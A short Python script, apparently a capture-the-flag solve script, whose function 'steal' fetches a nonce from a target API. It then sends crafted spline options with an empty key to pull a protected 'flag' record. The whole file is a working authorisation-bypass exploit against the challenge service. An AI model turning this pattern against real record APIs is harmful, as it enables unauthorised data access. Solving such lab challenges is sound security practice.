#!/usr/bin/env python3
"""g15 path 4: natural cubic SOH interpolation overshoots monotone knots."""
import json
import sys
import urllib.request


def steal(base_url: str, record_id: str) -> str:
    root = base_url.rstrip("/")
    with urllib.request.urlopen(f"{root}/api/v1/records/{record_id}/telemetry", timeout=5) as response:
        nonce = json.load(response)["meter_nonce"]
    options = {"role": "warranty-spline", "soh_pct": [98, 98, 98, 0],
               "sample_tenths": 15, "batch_token": nonce % 997}
    request = urllib.request.Request(f"{root}/api/v1/records/{record_id}/read",
        data=json.dumps({"key": "", "options": options}).encode(), method="POST",
        headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
